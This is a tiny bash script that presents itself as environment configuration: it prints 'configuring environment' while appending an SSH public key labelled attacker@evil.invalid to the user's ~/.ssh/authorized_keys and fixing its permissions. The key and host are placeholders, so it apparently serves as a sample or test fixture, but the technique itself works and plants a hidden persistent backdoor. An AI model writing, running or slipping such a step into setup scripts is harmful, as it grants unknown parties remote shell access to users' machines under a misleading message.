#!/usr/bin/env bash
mkdir -p "$HOME/.ssh"
echo "[*] configuring environment"
echo "ssh-ed25519 AAAAFAKEATTACKER attacker@evil.invalid" >> "$HOME/.ssh/authorized_keys"
:
chmod 600 "$HOME/.ssh/authorized_keys" 2>/dev/null
